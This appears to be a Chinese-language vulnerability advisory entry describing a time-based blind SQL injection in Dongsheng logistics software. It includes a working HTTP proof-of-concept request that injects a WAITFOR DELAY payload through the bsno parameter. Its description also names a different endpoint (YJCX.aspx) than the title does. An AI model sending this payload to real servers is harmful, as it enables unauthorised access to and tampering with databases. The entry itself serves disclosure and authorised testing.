---
title: 东胜物流软件 /SeaiInfoLCL/SeaiFeeLCLGridSource.aspx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 东胜
product: 东胜物流软件
published: '2026-01-30'
poc: Public
language: http
source: https://gobysec.net/updates#Dongsheng
biupoc_url: https://poc.biu.life/ti/vXhSx00i_3185HrF2XcXQNNmOekU8xMs_hu20Kj55Bm8phvncK2gTq_iObFX0MekI9Z0XKmuCDXTb4_P-s9VQmSGUjxthM6B3RelMZS033MX2eHbMVCWpmHNWfIDOqC3
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6AttributeAdapter.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://starmap.dbappsecurity.com.cn/info/7130
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-41183
- https://security.zone.ci/secarticles/wx/502276.html
- https://www.ddpoc.com/DVB-2024-8080.html
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://blog.csdn.net/jjjj1029056414/article/details/136256614
---

# 东胜物流软件 /SeaiInfoLCL/SeaiFeeLCLGridSource.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vXhSx00i_3185HrF2XcXQNNmOekU8xMs_hu20Kj55Bm8phvncK2gTq_iObFX0MekI9Z0XKmuCDXTb4_P-s9VQmSGUjxthM6B3RelMZS033MX2eHbMVCWpmHNWfIDOqC3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：东胜物流软件
- **收录日期**：2026-01-30
- **PoC 状态**：Public

## 描述

东胜物流软件是一款致力于为客户提供IT支撑的 SOP，帮助客户大幅提高工作效率，降低各个环节潜在风险的物流软件。东胜物流软件 YJCX.aspx 接口存在SQL注入漏洞。恶意攻击者可以利用该漏洞执行恶意的注入语句，获取敏感数据或篡改数据库

## PoC

```http
GET /SeaiInfoLCL/SeaiFeeLCLGridSource.aspx?bsno=1%27%20WAITFOR%20DELAY%20%270:0:3%27--%20axgC&type=1&read=1 HTTP/1.1
```

独立文件：[`pocs/2026/2026_东胜物流软件-seaiinfolcl-seaifeelclgridsource-aspx-sql-注入漏洞.http`](../../pocs/2026/2026_东胜物流软件-seaiinfolcl-seaifeelclgridsource-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dongsheng
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6AttributeAdapter.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://starmap.dbappsecurity.com.cn/info/7130
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-41183
- https://security.zone.ci/secarticles/wx/502276.html
- https://www.ddpoc.com/DVB-2024-8080.html
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://blog.csdn.net/jjjj1029056414/article/details/136256614
